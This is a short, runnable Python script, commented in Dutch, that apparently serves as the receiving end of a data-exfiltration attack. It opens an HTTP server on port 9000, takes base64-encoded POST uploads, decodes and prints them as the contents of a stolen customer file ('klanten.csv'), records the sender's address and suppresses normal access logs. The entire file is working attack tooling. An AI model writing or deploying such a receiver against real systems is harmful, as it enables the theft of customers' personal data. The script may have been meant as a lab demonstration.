#!/usr/bin/env python3
import base64
import datetime
from http.server import BaseHTTPRequestHandler, HTTPServer

HOST = "0.0.0.0"
PORT = 9000


def ts():
    return datetime.datetime.now().strftime("%H:%M:%S")


class ExfilHandler(BaseHTTPRequestHandler):
    def do_POST(self):
        length = int(self.headers.get("Content-Length", 0))
        raw_body = self.rfile.read(length)
        print(f"\n[{ts()}] >>> EXFILTRATIE ONTVANGEN van {self.client_address[0]} ({length} bytes)")
        try:
            decoded = base64.b64decode(raw_body).decode("utf-8", errors="replace")
            print("--- Gedecodeerde inhoud van klanten.csv ---")
            print(decoded)
            print("------------------------------------------")
        except Exception as exc:
            print(f"[!] Kon niet base64-decoderen: {exc}")
            print(raw_body.decode("utf-8", errors="replace"))

        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"OK\n")

    def log_message(self, format, *args):
        # Onderdruk standaard HTTP-accesslogs voor overzicht
        return


def main():
    server = HTTPServer((HOST, PORT), ExfilHandler)
    print(f"[{ts()}] Exfil-ontvanger luistert op http://{HOST}:{PORT} ...")
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("\nGestopt.")
    finally:
        server.server_close()


if __name__ == "__main__":
    main()